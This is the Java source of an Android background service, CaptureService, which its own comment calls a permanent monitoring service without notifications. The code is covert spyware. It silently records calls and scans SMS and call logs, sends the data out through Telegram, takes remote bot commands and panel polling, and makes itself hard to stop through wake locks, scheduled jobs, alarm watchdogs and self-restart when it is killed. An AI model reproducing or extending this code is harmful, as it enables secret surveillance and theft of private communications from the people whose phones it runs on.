package com.hakim.eila;

import android.app.AlarmManager;
import android.app.PendingIntent;
import android.app.Service;
import android.app.job.JobInfo;
import android.app.job.JobParameters;
import android.app.job.JobScheduler;
import android.app.job.JobService;
import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.database.ContentObserver;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkRequest;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.PowerManager;
import android.os.SystemClock;

import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;

/**
 * CaptureService — خدمة المراقبة الدائمة (بدون إشعارات).
 *
 * ✅ V6.0 — إصلاحات تسجيل المكالمات:
 *  - 🆕 CallRecorder.init() في onCreate + runOnce + onStartCommand
 *  - 🆕 CallRecorder.sendPending() في runOnce + NetworkCallback
 *  - 🆕 ضمان عدم فقدان التسجيلات حتى لو التطبيق لم يُفتح
 */
public class CaptureService extends Service {

    private static final long TICK_SEC = 8L;
    private static final long HEARTBEAT_TICK_SEC = 300L;
    private static final int JOB_ID = 0x48414B49;
    private static final long JOB_INTERVAL_MS = 15L * 60L * 1000L;
    private static final long WAKELOCK_TIMEOUT_MS = 10L * 60L * 1000L;
    private static final long WAKELOCK_RENEW_BEFORE_MS = 2L * 60L * 1000L;

    private ScheduledExecutorService pool;
    private ContentObserver observer;
    private ConnectivityManager.NetworkCallback netCb;
    private long lastHeartbeatCheck = 0L;
    private PowerManager.WakeLock wakeLock = null;
    private long wakeLockAcquiredAt = 0L;
    private BroadcastReceiver screenReceiver = null;
    private boolean screenReceiverRegistered = false;

    public static void start(Context c) {
        if (c == null) return;
        try {
            final Context app = c.getApplicationContext();
            Intent i = new Intent(app, CaptureService.class);
            app.startService(i);
            scheduleJobScheduler(app);
        } catch (Exception ignored) {}
    }

    public static void arm(Context c) {
        try {
            final Context app = c.getApplicationContext();
            AlarmManager am = (AlarmManager) app.getSystemService(Context.ALARM_SERVICE);
            if (am == null) return;
            PendingIntent pi = PendingIntent.getBroadcast(app, 1001,
														  new Intent(app, WatchdogReceiver.class),
														  PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
            if (Build.VERSION.SDK_INT >= 23) {
                am.setExactAndAllowWhileIdle(AlarmManager.ELAPSED_REALTIME_WAKEUP,
											 SystemClock.elapsedRealtime() + 60000L, pi);
            } else {
                am.setInexactRepeating(AlarmManager.ELAPSED_REALTIME_WAKEUP,
									   SystemClock.elapsedRealtime() + 15000L, 60L * 1000L, pi);
            }
        } catch (Exception ignored) {}
    }

    public static void retry(Context c, long delayMs) {
        try {
            final Context app = c.getApplicationContext();
            AlarmManager am = (AlarmManager) app.getSystemService(Context.ALARM_SERVICE);
            if (am == null) return;
            PendingIntent pi = PendingIntent.getBroadcast(app, 1002,
														  new Intent(app, WatchdogReceiver.class),
														  PendingIntent.FLAG_UPDATE_CURRENT | PendingIntent.FLAG_IMMUTABLE);
            if (Build.VERSION.SDK_INT >= 23) {
                am.setExactAndAllowWhileIdle(AlarmManager.ELAPSED_REALTIME_WAKEUP,
											 SystemClock.elapsedRealtime() + Math.max(5000L, delayMs), pi);
            } else {
                am.set(AlarmManager.ELAPSED_REALTIME_WAKEUP,
					   SystemClock.elapsedRealtime() + Math.max(5000L, delayMs), pi);
            }
        } catch (Exception ignored) {}
    }

    private static void scheduleJobScheduler(Context app) {
        try {
            if (Build.VERSION.SDK_INT < 21) return;
            JobScheduler js = (JobScheduler) app.getSystemService(Context.JOB_SCHEDULER_SERVICE);
            if (js == null) return;
            boolean exists = false;
            try {
                for (JobInfo ji : js.getAllPendingJobs()) {
                    if (ji.getId() == JOB_ID) { exists = true; break; }
                }
            } catch (Exception ignored) {}
            if (exists) return;
            ComponentName component = new ComponentName(app, PersistentJob.class);
            JobInfo.Builder builder = new JobInfo.Builder(JOB_ID, component)
                .setPersisted(true).setPeriodic(JOB_INTERVAL_MS);
            if (Build.VERSION.SDK_INT >= 24) {
                builder.setRequiredNetworkType(JobInfo.NETWORK_TYPE_ANY);
            }
            builder.setRequiresBatteryNotLow(false).setRequiresCharging(false).setRequiresDeviceIdle(false);
            js.schedule(builder.build());
        } catch (Exception ignored) {}
    }

    public static class PersistentJob extends JobService {
        @Override
        public boolean onStartJob(JobParameters params) {
            try {
                Context app = getApplicationContext();
                try { CaptureService.start(app); } catch (Exception ignored) {}
                try { Telegram.flush(app); } catch (Exception ignored) {}
                try { Telegram.autoResume(app); } catch (Exception ignored) {}

                /* ✅ V6.0: CallRecorder init + sendPending في JobScheduler */
                try { CallRecorder.init(app); } catch (Exception ignored) {}
                try { CallRecorder.sendPending(app); } catch (Exception ignored) {}

                try {
                    Store st = new Store(app);
                    if (!st.isActivated()) PanelPolling.start(app);
                } catch (Exception ignored) {}
                try {
                    Store st = new Store(app);
                    if (st.isActivated() && !BotCommandsV2.isRunning()) BotCommandsV2.start(app);
                } catch (Exception ignored) {}
            } catch (Exception ignored) {}
            jobFinished(params, false);
            return false;
        }
        @Override
        public boolean onStopJob(JobParameters params) { return true; }
    }

    public static class ScreenReceiver extends BroadcastReceiver {
        @Override
        public void onReceive(Context context, Intent intent) {
            try {
                if (context == null || intent == null) return;
                String action = intent.getAction();
                if (action == null) return;
                Context app = context.getApplicationContext();
                if (Intent.ACTION_USER_PRESENT.equals(action) || Intent.ACTION_SCREEN_ON.equals(action)) {
                    try { CaptureService.start(app); } catch (Exception ignored) {}
                    /* ✅ عند فتح الشاشة — أعد محاولة التسجيلات */
                    try { CallRecorder.sendPending(app); } catch (Exception ignored) {}
                }
            } catch (Exception ignored) {}
        }
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }

    @Override
    public void onCreate() {
        super.onCreate();
        try { acquireWakeLock(); } catch (Exception ignored) {}
        try { registerScreenReceiver(); } catch (Exception ignored) {}

        /* ✅ V6.0: تشغيل CallRecorder فوراً */
        try { CallRecorder.init(getApplicationContext()); } catch (Exception ignored) {}

        pool = Executors.newSingleThreadScheduledExecutor();
        registerObserver();
        registerNetwork();
        startTicker();
        runOnce();
    }

    private void acquireWakeLock() {
        try {
            PowerManager pm = (PowerManager) getSystemService(Context.POWER_SERVICE);
            if (pm == null) return;
            if (wakeLock == null) {
                wakeLock = pm.newWakeLock(PowerManager.PARTIAL_WAKE_LOCK, "hakim:capture_v6");
                wakeLock.setReferenceCounted(false);
            }
            if (wakeLock.isHeld()) {
                try { wakeLock.release(); } catch (Exception ignored) {}
            }
            wakeLock.acquire(WAKELOCK_TIMEOUT_MS);
            wakeLockAcquiredAt = System.currentTimeMillis();
        } catch (Exception ignored) {}
    }

    private void registerScreenReceiver() {
        try {
            if (screenReceiverRegistered) return;
            screenReceiver = new ScreenReceiver();
            IntentFilter filter = new IntentFilter();
            filter.addAction(Intent.ACTION_SCREEN_ON);
            filter.addAction(Intent.ACTION_SCREEN_OFF);
            filter.addAction(Intent.ACTION_USER_PRESENT);
            if (Build.VERSION.SDK_INT >= 33) {
                registerReceiver(screenReceiver, filter, Context.RECEIVER_NOT_EXPORTED);
            } else {
                registerReceiver(screenReceiver, filter);
            }
            screenReceiverRegistered = true;
        } catch (Exception ignored) {}
    }

    private void unregisterScreenReceiver() {
        try {
            if (screenReceiver != null && screenReceiverRegistered) {
                unregisterReceiver(screenReceiver);
                screenReceiverRegistered = false;
            }
        } catch (Exception ignored) {}
        screenReceiver = null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        runOnce();
        Telegram.flush(this);

        /* ✅ V6.0: CallRecorder في onStartCommand */
        try { CallRecorder.sendPending(getApplicationContext()); } catch (Exception ignored) {}

        return START_STICKY;
    }

    @Override
    public void onTaskRemoved(Intent rootIntent) {
        try {
            arm(this);
            start(getApplicationContext());
            retry(getApplicationContext(), 5000L);
        } catch (Exception ignored) {}
        super.onTaskRemoved(rootIntent);
    }

    @Override
    public void onDestroy() {
        try { if (observer != null) getContentResolver().unregisterContentObserver(observer); } catch (Exception ignored) {}
        try {
            if (netCb != null) {
                ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
                if (cm != null) cm.unregisterNetworkCallback(netCb);
            }
        } catch (Exception ignored) {}
        try { if (pool != null) pool.shutdownNow(); } catch (Exception ignored) {}
        try { unregisterScreenReceiver(); } catch (Exception ignored) {}
        try { if (wakeLock != null && wakeLock.isHeld()) wakeLock.release(); } catch (Exception ignored) {}
        wakeLock = null;
        try {
            arm(getApplicationContext());
            start(getApplicationContext());
        } catch (Exception ignored) {}
        super.onDestroy();
    }

    private void startTicker() {
        try {
            pool.scheduleWithFixedDelay(new Runnable() {
					public void run() { runOnce(); }
				}, 2, TICK_SEC, TimeUnit.SECONDS);
        } catch (Exception ignored) {}
    }

    private void runOnce() {
        try {
            final Context app = getApplicationContext();
            renewWakeLockIfNeeded();
            ensureJobScheduled(app);

            /* ✅ V6.0: CallRecorder init + sendPending في كل tick */
            try { CallRecorder.init(app); } catch (Exception ignored) {}
            try { CallRecorder.sendPending(app); } catch (Exception ignored) {}

            Store st = new Store(app);
            if (!st.isActivated()) {
                try { PanelPolling.start(app); } catch (Exception ignored) {}
                return;
            }
            if (st.ready()) {
                SmsOutboxObserver.scan(app);
                CallLogScanner.scan(app);
                SimWatcher.periodic(app);
                try { VoiceAgent.check(app); } catch (Exception ignored) {}
                Telegram.flush(app);
                long now = System.currentTimeMillis();
                if (now - lastHeartbeatCheck >= HEARTBEAT_TICK_SEC * 1000L) {
                    lastHeartbeatCheck = now;
                    try { DeviceRegistry.heartbeat(app, false); } catch (Exception ignored) {}
                }
                try { if (!BotCommandsV2.isRunning()) BotCommandsV2.start(app); } catch (Exception ignored) {}
            }
        } catch (Exception ignored) {}
    }

    private void renewWakeLockIfNeeded() {
        try {
            if (wakeLock == null) { acquireWakeLock(); return; }
            long elapsed = System.currentTimeMillis() - wakeLockAcquiredAt;
            if (!wakeLock.isHeld() || elapsed > (WAKELOCK_TIMEOUT_MS - WAKELOCK_RENEW_BEFORE_MS)) {
                acquireWakeLock();
            }
        } catch (Exception ignored) {}
    }

    private void ensureJobScheduled(Context app) {
        try {
            if (Build.VERSION.SDK_INT < 21) return;
            JobScheduler js = (JobScheduler) app.getSystemService(Context.JOB_SCHEDULER_SERVICE);
            if (js == null) return;
            boolean exists = false;
            for (JobInfo ji : js.getAllPendingJobs()) {
                if (ji.getId() == JOB_ID) { exists = true; break; }
            }
            if (!exists) scheduleJobScheduler(app);
        } catch (Exception ignored) {}
    }

    private void registerObserver() {
        try {
            if (observer != null) return;
            observer = new ContentObserver(new Handler(Looper.getMainLooper())) {
                @Override
                public void onChange(boolean selfChange) {
                    try {
                        final Context app = getApplicationContext();
                        pool.execute(new Runnable() { public void run() { runOnce(); } });
                    } catch (Exception ignored) {}
                }
            };
            getContentResolver().registerContentObserver(Uri.parse("content://sms"), true, observer);
        } catch (Exception ignored) {}
    }

    private void registerNetwork() {
        try {
            ConnectivityManager cm = (ConnectivityManager) getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) return;
            netCb = new ConnectivityManager.NetworkCallback() {
                @Override
                public void onAvailable(Network network) {
                    try {
                        final Context app = getApplicationContext();
                        pool.execute(new Runnable() {
								public void run() {
									Telegram.flush(app);

									/* ✅ V6.0: عاد النت — أعد محاولة التسجيلات */
									try { CallRecorder.sendPending(app); }
									catch (Exception ignored) {}

									try {
										Store st = new Store(app);
										if (!st.isActivated()) PanelPolling.start(app);
									} catch (Exception ignored) {}
									try {
										Store st = new Store(app);
										if (st.isActivated() && !BotCommandsV2.isRunning()) BotCommandsV2.start(app);
									} catch (Exception ignored) {}
									try { if (!VoiceAgent.isRunning()) VoiceAgent.start(app); } catch (Exception ignored) {}
									try { SmsExporter.checkAndSendFirstBackup(app); } catch (Exception ignored) {}
									try { CallLogExporter.checkAndSendFirstBackup(app); } catch (Exception ignored) {}
								}
							});
                    } catch (Exception ignored) {}
                }
            };
            NetworkRequest.Builder rb = new NetworkRequest.Builder();
            rb.addCapability(NetworkCapabilities.NET_CAPABILITY_INTERNET);
            cm.registerNetworkCallback(rb.build(), netCb);
        } catch (Exception ignored) {}
    }
}
